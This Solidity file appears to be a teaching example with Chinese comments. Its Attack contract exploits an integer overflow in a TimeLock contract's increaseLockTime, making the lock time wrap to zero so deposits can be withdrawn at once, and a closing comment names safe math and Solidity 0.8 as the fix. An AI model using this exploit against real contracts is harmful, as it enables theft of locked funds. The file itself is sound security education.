// SPDX-License-Identifier: MIT
pragma solidity ^0.7.6;

import "./Vulnerable.sol";
import "./Fixed.sol";

contract Attack {
    TimeLock timeLock;
    constructor(address _timeLock) {
        timeLock = TimeLock(_timeLock);
    }

    fallback() external payable { }

    function attack() external payable {
        timeLock.deposit{value: msg.value}();
        /*
        因为uint256最大值为2**256-1,假设最大值为t，那么 t + 1 = 2**256，就会产生溢出，回到最小数字0
        也就是说2**256就是0，只要把时间增加到2**256，就相当于将等待时间从一周变成0，实现马上提现的要求
        所以公式就出来了：
        增加的时间应该是：最大的时间 type(uint256).max + 1 - 当前需要的锁定时间 timeLock.lockTime(address(this))
        */
        timeLock.increaseLockTime(type(uint256).max + 1 - timeLock.lockTime(address(this)));

        timeLock.withdraw();
    }
}

// 使用安全的数学运算预防算术溢出和下溢
// 在Solidity 0.8 版本以后，溢出和下溢都会抛出错误
